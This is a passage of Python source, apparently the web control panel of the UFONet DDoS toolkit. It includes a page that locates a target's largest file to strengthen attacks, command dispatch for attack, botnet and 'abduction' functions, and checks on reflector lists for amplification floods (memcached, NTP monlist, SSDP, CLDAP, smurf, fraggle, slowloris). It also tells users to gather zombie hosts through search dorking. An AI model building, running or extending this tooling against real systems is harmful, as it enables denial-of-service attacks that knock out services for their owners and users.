AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAQAAACsAAADDAAAA/QAAAMkAAAAeAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAADAAAAIwAAAD1AAAA7wAAAIYAAAAfAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAANAAAAWwAAAM8AAAD9AAAAwwAAAC8AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAoAAAB+AAAA9AAAAPsAAADTAAAAYwAAAAgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAQAAADUAAAC2AAAA9AAAAP0AAACvAAAAHwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAXAAAANkAAAD5AAAA/gAAAN8AAACMAAAAUQAAADAAAAAqAAAALAAAAEEAAAB2AAAAwgAAAPsAAAD8AAAA6AAAAJYAAAATAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAACYAAACCAAAAzQAAAPoAAAD+AAAA/AAAAPYAAADvAAAA8wAAAPoAAAD+AAAA/QAAAOUAAACcAAAARwAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAEwAAADwAAACKAAAAxQAAAOoAAAD3AAAA8AAAANcAAACgAAAAWAAAABwAAAAIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=='>"

        self.pages["/author"] = self.pages["/header"] + """<style>.container{display:-webkit-box;display:-ms-flexbox;display:flex;-webkit-box-align:center;-ms-flex-align:center;align-items:center;-webkit-box-pack:center;-ms-flex-pack:center;justify-content:center;}svg{max-width:8rem;}.masking{-webkit-transform: scale(0);transform:scale(0);-webkit-transform-origin:178px;transform-origin:178px;-webkit-animation: scale 3s linear infinite; animation: scale 3s linear infinite;}@-webkit-keyframes scale{80%{opacity: 1;}100%{-webkit-transform: scale(1);transform: scale(1);opacity: 0;}}@keyframes scale{80% {opacity: 1;}100%{-webkit-transform: scale(1);transform: scale(1);opacity: 0;}}</style>
</head>
<body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<center>

<table cellpadding="38" cellspacing="38">
<tr>
 <td>
<table cellpadding="24" cellspacing="25" border="1">
<tr>
 <td><pre>"""+self.author_text+"""</pre></td>
</tr>
</table>
</td></tr></table>
""" + self.pages["/footer"]

        self.pages["/treemap"] = self.pages["/header"] + """<style>.container{display:-webkit-box;display:-ms-flexbox;display:flex;-webkit-box-align:center;-ms-flex-align:center;align-items:center;-webkit-box-pack:center;-ms-flex-pack:center;justify-content:center;}svg{max-width:8rem;}.masking{-webkit-transform: scale(0);transform:scale(0);-webkit-transform-origin:178px;transform-origin:178px;-webkit-animation: scale 3s linear infinite; animation: scale 3s linear infinite;}@-webkit-keyframes scale{80%{opacity: 1;}100%{-webkit-transform: scale(1);transform: scale(1);opacity: 0;}}@keyframes scale{80% {opacity: 1;}100%{-webkit-transform: scale(1);transform: scale(1);opacity: 0;}}</style>
</head>
<body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<table cellpadding="38" cellspacing="38">
<tr>
 <td>
<div>
<link type="text/css" href="js/treemap.css" rel="stylesheet" />
<script language="javascript" type="text/javascript" src="js/jit.js"></script>
<script language="javascript" type="text/javascript" src="js/treemap.js"></script>
 <div id="infovis"></div>    
</div>
</td></tr></table><center>
""" + self.pages["/footer"]

        self.pages["/inspect"] = self.pages["/header"] + """<script language="javascript"> 
function Requests() {
        var win_requests = window.open("requests","_blank","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Start(){
        target=document.getElementById("target").value
        String.prototype.startsWith = function(prefix){
        return this.indexOf(prefix) === 0;
        }
        if(target.startsWith("http")){
        params="target="+escape(target)

        }else{
          window.alert("You need to enter a valid url: http(s)://target.com/page.html");
          return
        }
        runCommandX("cmd_inspect",params)
}
</script>
</head>
<body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<center>
<table cellpadding="38" cellspacing="38">
<tr>
 <td>
 </td>
 <td>
	<table bgcolor="black" cellpadding="24" cellspacing="25" border="1">
	<tr>
<td>
<pre>
  This feature will provide you the biggest file on target. 
  You can use this before to attack to be more effective.

  <button title="Configure how you will perform requests (proxy, HTTP headers, etc)..." onclick="Requests()">Configure requests</button> 

<hr>
  Set page to crawl: <input type="text" name="target" id="target" size="30" placeholder="http(s)://target.com/list_videos.php">

<hr>
   <button title="Start to search for biggest file on your target..." onClick=Start() style="color:yellow; height:40px; width:240px; font-weight:bold; background-color:red; border: 2px solid yellow;">INSPECT!</button></pre>
</td></tr></table>
<br><br><hr><br>
<div id="cmdOut"></div><center>""" + self.pages["/footer"]

        self.pages["/ranking"] = self.pages["/header"] + """<script language="javascript">
function Grid() {
        var win_grid = window.open("grid","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Stats() {
        var win_stats = window.open("stats","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Board() {
        var win_board = window.open("board","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Links() {
        var win_links = window.open("links","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Streams() {
        var win_streams = window.open("streams","_parent","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Sync_ranking(){
    ranking_source=document.getElementById("ranking_source").value
    if(ranking_source == "") {
        window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
        return
    }else{
        params="ranking_source="+escape(ranking_source)
        runCommandX("cmd_refresh_ranking",params)
         document.getElementById("nb1").style.display = "none";
         document.getElementById("nb1").style.display = "block";
        setTimeout("location.reload()", 10000)
    }
  }
</script></head>
<body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<center>
<table bgcolor="black" cellpadding="24" cellspacing="25" border="0"><tr>
  <td><a href="javascript:alert('Commander DPR says: I love new blood!! """ + self.ranking + """, in the Ranking section you can see information about how to raise your grade, meet the best UFOMasters, be close to those who are like you and try to find partners to dominate the multi-verse... Until then: Dont be evil!');"><img src='data:image/png;base64,"""+self.commander_img+"""'></a></td>
  <td>GRADUATION/CLANS device: <font color='green'>ON</font><br><br><button title="Review stats from other motherships and share yours with them..." onclick="Grid()">VISIT GRID!</button> <button title="Visit your own stats..." onclick="Stats()">VISIT STATS!</button><br><br><button title="Visit board panel..." onclick="Board()">VISIT BOARD!</button> <button title="Visit data links..." onclick="Links()">VISIT LINKS!</button> <button title="Visit Streams..." onclick="Streams()">VISIT STREAMS!</button></td>
</tr></table>
<table cellpadding="5" cellspacing="10">
<tr>
<td align="center">
 Your ranking is: <b>""" + str(self.ranking) + """</b>
 </td>
 </tr>
 <tr>
 <td>
<table border="1" cellpadding="10" cellspacing="10">
<tr>
 <td align="center"><b><u>GRADE:</u></b></td><td align="center"><b><u>RANKING:</u></b></td><td align="center"><b><u>REQUIRED:</u></b></td></tr>
<tr>
    <td align="center"><font color='orange' size='4'>-</font></td><td align="center"><font color='orange'>Unknown</font></td><td align='center'><a style="text-decoration:none" href="javascript:alert('You havent a correct key set on your configuration to unmask this Motherships!');">KEY?</a></td></tr>
 <tr>
 <td align="center"><font color='white' size='4'>*</font></td><td align="center"><font color='white'>Rookie</font></td><td align='center'><font color='white'>missions<4</font></td></tr>
 <tr>
 <td align="center"><font color='cyan' size='4'>**</font></td><td align="center"><font color='cyan'>Mercenary</font></td><td align='center'><font color='cyan'>missions>4</font></td></tr>
 <tr>
  <td align="center"><font color='blueviolet' size='4'>***</font></td><td align="center"><font color='blueviolet'>Bandit</font></td><td align='center'><font color='blueviolet'>crashed=1</font></td></tr>
 <tr>
   <td align="center"><font color='blue' size='4'>****</font></td><td align="center"><font color='blue'>UFOmmander!</font></td><td align='center'><font color='blue'>crashed>1<4</font></td></tr>
 <tr>
    <td align="center"><font color='red' size='4'>&#x25BC;</font></td><td align="center"><font color='red'>UFOl33t!</font></td><td align='center'><font color='red'><a style="text-decoration:none" href="javascript:alert('Secret Achievement!');">???</a></font></td></tr>
 </table>
 </td>
 </tr></table>
<br>
<table cellpadding="5" cellspacing="10">
 <tr>
<td>Blackhole/IP:</td>
<td><input type="text" name="ranking_source" id="ranking_source" size="20" value='"""+default_blackhole+"""'></td>
<td><button title="Syncronize data from a blackhole with your device..." onclick="Sync_ranking()">DOWNLOAD!</button></td>
</tr></table>
<br>
<div id="nb2" style="display: none;">"""+str(self.extract_ranking_table())+"""</div>
Last update: <font color='"""+ self.ranking_status_color + """'>"""+ self.ranking_datetime + """</font><br><br>
<div id="cmdOut"></div>
<div id="nb1" style="display: block;">"""+self.ranking_text+"""</div>
<table bgcolor="black" cellpadding="5" cellspacing="10" border="0"><tr>
 <td>
</td><td>
<table border="1" cellpadding="5" cellspacing="10">
<tr>
 <td align="center"><b><u>TOTAL_ON_GRID:</u></b></td><td align="center"><b><u>"""+str(self.ranking_grid_total)+"""</u></b></td></tr>
 <tr>
 <td align="center"><font color='orange'>Unknown</font></td><td align='center'><font color='orange'>"""+str(self.ranking_grid_unknown)+"""</font></td></tr>
  <tr>
 <td align="center"><font color='white'>Rookie</font></td><td align='center'><font color='white'>"""+str(self.ranking_grid_rookie)+"""</font></td></tr>
  <tr>
 <td align="center"><font color='cyan'>Mercenary</font></td><td align='center'><font color='cyan'>"""+str(self.ranking_grid_mercenary)+"""</font></td></tr>
  <tr>
 <td align="center"><font color='blueviolet'>Bandit</font></td><td align='center'><font color='blueviolet'>"""+str(self.ranking_grid_bandit)+"""</font></td></tr>
  <tr>
 <td align="center"><font color='blue'>UFOmmander!</font></td><td align='center'><font color='blue'>"""+str(self.ranking_grid_ufommander)+"""</font></td></tr>
  <tr>
 <td align="center"><font color='red'>UFOl33t!</font></td><td align='center'><font color='red'>"""+str(self.ranking_grid_ufoleet)+"""</font></td></tr>
</table>
</td><td>
<table border="1" cellpadding="5" cellspacing="10">
<tr>
 <td><b><u>TOP_5_MOTHERSHIPS:</u></b></td></tr>
<tr>
<td align='center'>"""+str(self.ranking_top5_player1)+"""</td></tr>
<tr>
<td align='center'>"""+str(self.ranking_top5_player2)+"""</td></tr>
<tr>
<td align='center'>"""+str(self.ranking_top5_player3)+"""</td></tr>
<tr>
<td align='center'>"""+str(self.ranking_top5_player4)+"""</td></tr>
<tr>
<td align='center'>"""+str(self.ranking_top5_player5)+"""</td></tr>
</table>
</td><td>
<table border="1" cellpadding="5" cellspacing="10">
<tr>
 <td><b><u>RANDOM_SIMILAR:</u></b></td></tr>
<tr>
<td align='center'>"""+str(self.ranking_similar_player1)+"""</td></tr>
<tr>
<td align='center'>"""+str(self.ranking_similar_player2)+"""</td></tr>
<tr>
<td align='center'>"""+str(self.ranking_similar_player3)+"""</td></tr>
</table>
</td><td>
<table border="1" cellpadding="5" cellspacing="10">
<tr>
 <td><b><u>AI_SUGGESTION:</u></b></td></tr>
<tr>
 <td align='center'>"""+str(self.ranking_top1_player1)+"""</td></tr>
</table>
</td>
</tr></table>
</center>
<hr>
""" + self.pages["/footer"]

        self.pages["/lib.js"] = """function loadXMLDoc() {
        var xmlhttp;
        if (window.XMLHttpRequest) {
                // code for IE7+, Firefox, Chrome, Opera, Safari
                xmlhttp = new XMLHttpRequest();
        } else {
                // code for IE6, IE5
                xmlhttp = new ActiveXObject("Microsoft.XMLHTTP");
        }
        xmlhttp.onreadystatechange = function() {
                if (xmlhttp.readyState == 4 ) {
                   if(xmlhttp.status == 200){
                           document.getElementById("cmdOut").innerHTML = xmlhttp.responseText;
                           setTimeout("loadXMLDoc()", 3000); 
                   }
                }
        }
        xmlhttp.send();
}
function runCommandX(cmd,params) {
        var xmlhttp;
        if (window.XMLHttpRequest) {
                // code for IE7+, Firefox, Chrome, Opera, Safari
                xmlhttp = new XMLHttpRequest();
        } else {
                // code for IE6, IE5
                xmlhttp = new ActiveXObject("Microsoft.XMLHTTP");
        }
        xmlhttp.onreadystatechange = function() {
                if (xmlhttp.readyState == 4 ) {
                   if(xmlhttp.status == 200){
								if(cmd.indexOf("?")!=-1){
									s=cmd.split("?")
									cmd=s[0]
									params=s[1]
								}
                                document.getElementById("cmdOut").innerHTML = xmlhttp.responseText;
                                //document.getElementById("cmdOut").scrollIntoView();
                                newcmd=cmd
                                if(newcmd=="cmd_list_army"||newcmd=="cmd_list_nodes"||newcmd=="cmd_view_army"||newcmd=="cmd_list_zombies"||newcmd=="cmd_list_aliens"|| newcmd=="cmd_list_droids"||newcmd=="cmd_list_ucavs"||newcmd=="cmd_list_rpcs"||newcmd=="cmd_view_changelog"){ //do not refresh listing army
                                    return;
                                } else {
                                if(newcmd=="cmd_test_army" || newcmd=="cmd_download_nodes" || newcmd=="cmd_test_all" || newcmd=="cmd_test_offline" || newcmd=="cmd_test_rpcs" || newcmd=="cmd_attack" || newcmd=="cmd_refresh_blackholes" || newcmd=="cmd_refresh_news" || newcmd=="cmd_refresh_tv" || newcmd=="cmd_refresh_missions" || newcmd=="cmd_sync_grid" || newcmd=="cmd_sync_board" || newcmd=="cmd_sync_wargames" || newcmd=="cmd_sync_links" || newcmd=="cmd_sync_globalnet" || newcmd=="cmd_sync_streams" || newcmd=="cmd_send_message_board" || newcmd=="cmd_transfer_grid" || newcmd=="cmd_transfer_wargame" || newcmd=="cmd_transfer_link" || newcmd=="cmd_transfer_globalnet" || newcmd=="cmd_transfer_stream" || newcmd=="cmd_decrypt" || newcmd=="cmd_decrypt_moderator_board" || newcmd=="cmd_decrypt_grid" || newcmd=="cmd_decrypt_wargames" || newcmd=="cmd_decrypt_links" || newcmd=="cmd_decrypt_globalnet" || newcmd=="cmd_decrypt_streams" || newcmd=="cmd_decrypt_tv" || newcmd=="cmd_inspect" || newcmd=="cmd_abduction" || newcmd=="cmd_download_botnet_ip" || newcmd=="cmd_upload_botnet_ip" || newcmd=="cmd_attack_me" || newcmd=="cmd_check_tool" || newcmd=="cmd_check_tor" || newcmd=="cmd_edit_supply" || newcmd=="cmd_job_remove" || newcmd=="cmd_job_remove_all" || newcmd=="cmd_job_add" || newcmd =="cmd_job_add_all" || newcmd=="cmd_job_cancel" || newcmd=="cmd_job_cancel_all" || newcmd=="cmd_job_filter" || newcmd=="cmd_link_filter" || newcmd=="cmd_globalnet_filter" || newcmd=="cmd_stream_filter" || newcmd=="cmd_grid_filter" || newcmd=="cmd_search") newcmd=newcmd+"_update"
								//do not refresh if certain text on response is found
								if(newcmd.match(/update/) && 
										(
								  xmlhttp.responseText.match(/Generating random exit/) ||
 								  xmlhttp.responseText.match(/Biggest File/) ||
                                                                  xmlhttp.responseText.match(/Abduction finished/) ||
								  xmlhttp.responseText.match(/Not any zombie active/) ||
     								  xmlhttp.responseText.match(/Target looks OFFLINE/) ||
                                                                  xmlhttp.responseText.match(/Unable to connect to target/) ||
                                                                  xmlhttp.responseText.match(/Something wrong/) ||
                                                                  xmlhttp.responseText.match(/Target url not valid/) ||
                                                                  xmlhttp.responseText.match(/updated/) ||
                                                                  xmlhttp.responseText.match(/For HELP use:/) ||
                                                                  xmlhttp.responseText.match(/Not any .git repository found/) ||
                                                                  xmlhttp.responseText.match(/End of /) ||
                                                                  xmlhttp.responseText.match(/Exiting /) ||
								  xmlhttp.responseText.match(/Bye/)
										) 
											) return;
                                setTimeout(function(){runCommandX(newcmd,params)}, 3000);
								return;}
                   }
                }
        }
		if(typeof params != "undefined") cmd=cmd+"?"+params
        xmlhttp.open("GET", cmd, true);
        xmlhttp.send();
}
"""
        self.pages["/requests"] = self.html_requests()
        self.pages["/board_profile"] = self.html_board_profile()
        self.pages["/grid_profile"] = self.html_grid_profile()

    def buildGetParams(self, request):
        params = {}
        try:
            path = re.findall(r"^GET ([^\s]+)", request.decode('utf-8'))
        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
            path = re.findall(r"^GET ([^\s]+)", request)
        if path:
            path = path[0]
            start = path.find("?")
            if start != -1:
                # C1/M2: the four special cases below returned the RAW,
                # unfiltered remainder of the query string and swallowed every
                # other parameter. Everything now goes through the same loop:
                # unquote, badkeys, and the PARAM_VALIDATORS choke point.
                for param in path[start+1:].split("&"):
                    f = param.split("=", 1)
                    if len(f) == 2:
                        var = f[0]
                        value = f[1]
                        value = value.replace("+", " ") # quoted space
                        value = urllib.parse.unquote(value)
                        for key in badkeys: # sanitize user-input badkeys
                            if key in value:
                                value = value.replace(key, " ")
                        params[var] = value
        return params

    def save_profile(self,pGet):
        # set values for profile configuration from html form to json file
        if "profile_token" in list(pGet.keys()):
            profile_token = pGet["profile_token"]
        else:
            profile_token = self.profile_token
        if "profile_icon" in list(pGet.keys()):
            profile_icon = pGet["profile_icon"]
        else:
            profile_icon = self.profile_icon
        if "profile_nick" in list(pGet.keys()):
            profile_nick = pGet["profile_nick"]
        else:
            profile_nick = self.profile_nick
        # set new values on boardcfg json file 
        with open(self.mothership_boardcfg_file, "w") as f:
            json.dump({"profile_token": profile_token, "profile_icon": profile_icon, "profile_nick": profile_nick}, f, indent=4)

    def save_grid(self,pGet):
        # set values for profile configuration from html form to json file
        if "grid_token" in list(pGet.keys()):
            grid_token = pGet["grid_token"]
        else:
            grid_token = self.grid_token
        if "grid_contact" in list(pGet.keys()):
            grid_contact = pGet["grid_contact"]
        else:
            grid_contact = self.grid_contact
        if "grid_nick" in list(pGet.keys()):
            grid_nick = pGet["grid_nick"]
        else:
            grid_nick = self.grid_nick
        # set new values on gridcfg json file 
        with open(self.mothership_gridcfg_file, "w") as f:
            json.dump({"grid_token": grid_token, "grid_contact": grid_contact, "grid_nick": grid_nick}, f, indent=4)

    def save_cfg(self,pGet):
        # set values for requests configuration from html form to json file
        if "rproxy" in list(pGet.keys()):
            frm_rproxy = pGet["rproxy"].replace(" ","/")
        else:
            frm_rproxy = self.rproxy
        if "ruseragent" in list(pGet.keys()):
            frm_ruseragent = pGet["ruseragent"]
        else:
            frm_ruseragent = self.ruseragent
        if "rreferer" in list(pGet.keys()):
            frm_rreferer = pGet["rreferer"]
        else:
            frm_rreferer = self.rreferer
        if "rhost" in list(pGet.keys()):
            frm_rhost = pGet["rhost"]
        else:
            frm_rhost = self.rhost
        if "rxforw" in list(pGet.keys()):
            frm_rxforw = pGet["rxforw"]
        else:
            if "update" in list(pGet.keys()):
                frm_rxforw = ""
            else:
                frm_rxforw = self.rxforw
        if "rxclient" in list(pGet.keys()):
            frm_rxclient = pGet["rxclient"]
        else:
            if "update" in list(pGet.keys()):
                frm_rxclient = ""
            else:
                frm_rxclient = self.rxclient
        if "rtimeout" in list(pGet.keys()):
            frm_rtimeout = pGet["rtimeout"]
        else:
            frm_rtimeout = self.rtimeout
        if "rretries" in list(pGet.keys()):
            frm_rretries = pGet["rretries"]
        else:
            frm_rretries = self.rretries
        if "rdelay" in list(pGet.keys()):
            frm_rdelay = pGet["rdelay"]
        else:
            frm_rdelay = self.rdelay
        if "threads" in list(pGet.keys()):
            frm_threads = pGet["threads"]
        else:
            frm_threads = self.threads
        if "rssl" in list(pGet.keys()):
            frm_rssl = pGet["rssl"]
        else:
            if "update" in list(pGet.keys()):
                frm_rssl = ""
            else:
                frm_rssl = self.rssl
        # set new values on webcfg json file 
        with open(self.mothership_webcfg_file, "w") as f:
            json.dump({"rproxy": frm_rproxy, "ruseragent": frm_ruseragent, "rreferer": frm_rreferer, "rhost": frm_rhost, "rxforw": frm_rxforw, "rxclient": frm_rxclient, "rtimeout": frm_rtimeout, "rretries": frm_rretries, "rdelay": frm_rdelay, "threads":frm_threads, "rssl":frm_rssl}, f, indent=4)

    def get(self, request):
        # set request options of the user
        cmd_options = "--proxy='" + self.rproxy + "' --user-agent='" + self.ruseragent + "' --referer='" + self.rreferer + "' --host='" + self.rhost + "' --timeout='" + self.rtimeout + "' --retries='" + self.rretries + "' --delay='" + self.rdelay +"'" + " --threads='"+self.threads+"'"
        if self.rxforw == "on":
            cmd_options = cmd_options + " --xforw"
        if self.rxclient == "on":
            cmd_options = cmd_options + " --xclient"
        if self.rssl == "on":
            cmd_options = cmd_options + " --force-ssl"
        cmd_options = cmd_options + " --force-yes" # no raw_input allowed on webgui
        runcmd = ""
        try:
            res = re.findall(r"^GET ([^\s]+)", request.decode('utf-8'))
        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
            res = re.findall(r"^GET ([^\s]+)", request)
        if res is None or len(res)==0:
            return
        pGet = {}
        page = res[0]
        paramStart = page.find("?")
        if paramStart != -1:
            page = page[:paramStart]
            try:
                pGet = self.buildGetParams(request.decode('utf-8'))
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                pGet = self.buildGetParams(request)
            # C1/C2 choke point: every value that will reach a command, a page
            # or a file must pass its validator first (dangerous values are
            # dropped with a log line, never passed through).
            pGet = validate_params(pGet)
        if page.startswith("/js/") or page.startswith("/images/") or page.startswith("/maps/") or page.startswith("/markers/"):
            _static = safe_static_path(page)  # H4: '../' escapes used to read any file
            if _static is not None and os.path.isfile(_static):
                 try:
                     f=open(_static,'r',encoding="utf-8")
                     data = f.read()
                     self.pages[page]=data
                 except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                     f=open(_static,'rb') # ajax map related
                     data = f.read()
                     self.pages[page]=data
            elif page == "/js/ajax.js":
                global _AJAX_MAP_CACHE
                if _AJAX_MAP_CACHE is None:
                    from .ajaxmap import AjaxMap
                    import io, contextlib
                    _buf = io.StringIO()
                    with contextlib.redirect_stdout(_buf), contextlib.redirect_stderr(_buf):
                        _AJAX_MAP_CACHE = AjaxMap()
                self.pages[page] = _AJAX_MAP_CACHE.ajax(pGet)
        if page == "/cmd_mods_status":
            from core._botnet import is_placeholder as _is_ph_s
            def _cr(fp):
                try:
                    with open(fp) as _f:
                        return sum(1 for _l in _f if _l.strip() and not _is_ph_s(_l.strip()))
                except Exception:
                    return 0
            _ref = {
                "memcached": "botnet/memcached.txt", "chargen": "botnet/chargen.txt",
                "cldap": "botnet/cldap.txt", "ssdp": "botnet/ssdp.txt",
                "qotd": "botnet/qotd.txt", "tftp": "botnet/tftp.txt",
                "wsdisco": "botnet/wsdisco.txt", "coap": "botnet/coap.txt",
                "mssql": "botnet/mssql.txt", "arms": "botnet/arms.txt",
                "plex": "botnet/plex.txt", "netbios": "botnet/netbios.txt",
                "ripv1": "botnet/ripv1.txt", "middlebox": "botnet/middlebox.txt",
                "tachyon": "botnet/dns.txt", "monlist": "botnet/ntp.txt",
                "sniper": "botnet/snmp.txt",
            }
            self.pages["/cmd_mods_status"] = " ".join(_n+"="+str(_cr(_p)) for _n,_p in _ref.items())
        if page == "/cmd_army_check":
            from core._botnet import is_placeholder as _is_ph
            def _count_real(fp):
                try:
                    with open(fp) as _f:
                        return sum(1 for _l in _f if _l.strip() and not _is_ph(_l.strip()))
                except Exception:
                    return 0
            _mode = pGet.get("mod_only", "off")
            _mod_files = {
                "memcached": "botnet/memcached.txt", "chargen": "botnet/chargen.txt",
                "cldap": "botnet/cldap.txt", "ssdp": "botnet/ssdp.txt",
                "qotd": "botnet/qotd.txt", "tftp": "botnet/tftp.txt",
                "wsdisco": "botnet/wsdisco.txt", "coap": "botnet/coap.txt",
                "mssql": "botnet/mssql.txt", "arms": "botnet/arms.txt",
                "plex": "botnet/plex.txt", "netbios": "botnet/netbios.txt",
                "ripv1": "botnet/ripv1.txt", "middlebox": "botnet/middlebox.txt",
                "tachyon": "botnet/dns.txt", "monlist": "botnet/ntp.txt",
                "sniper": "botnet/snmp.txt",
            }
            _http_only = {"loic", "loris", "slowread", "goldeneye", "rapidreset", "finflood",
                          "ufosyn", "xmas", "nuke", "ufoack", "uforst", "droper", "overlap",
                          "pinger", "ufoudp", "spray", "smurf", "fraggle", "dbstress"}
            if _mode != "on":
                _real = _count_real(self.zombies_file)
                self.pages["/cmd_army_check"] = "ok" if _real > 0 else "err=No real entries in botnet/zombies.txt. Populate via dorking: ./ufonet -s 'page.php?url='"
            else:
                _missing = []
                _has_any = False
                for _name in list(_mod_files.keys()) + list(_http_only):
                    _v = pGet.get(_name, "0")
                    try:
                        _vn = int(_v) if _v else 0
                    except Exception:
                        _vn = 0
                    if _vn <= 0 and _name != "dbstress":
                        continue
                    if _name == "dbstress" and not _v:
                        continue
                    if _name in _http_only:
                        _has_any = True
                        continue
                    _fp = _mod_files[_name]
                    if _count_real(_fp) > 0:
                        _has_any = True
                    else:
                        _missing.append(_name)
                if _has_any:
                    self.pages["/cmd_army_check"] = "ok"
                else:
                    if _missing:
                        self.pages["/cmd_army_check"] = "err=Selected mods have no real reflectors: " + ", ".join(_missing) + ". Populate botnet/<mod>.txt with real IPs."
                    else:
                        self.pages["/cmd_army_check"] = "err=No Extra(s) selected"
        if page == "/cmd_check_tool":
            self.pages["/cmd_check_tool"] = "<pre>Waiting for updates results...</pre>"
            runcmd = "("+python_version+" -i ufonet --update |tee /tmp/out) &"
        if page == "/cmd_check_tool_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_check_tool_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_check_tor":
            self.pages["/cmd_check_tor"] = "<pre>Waiting for results from the Tor check...</pre>"
            runcmd = "("+python_version+" -i ufonet --check-tor |tee /tmp/out) &"
        if page == "/cmd_check_tor_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_check_tor_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_view_changelog":
           f = open("docs/VERSION", "r")
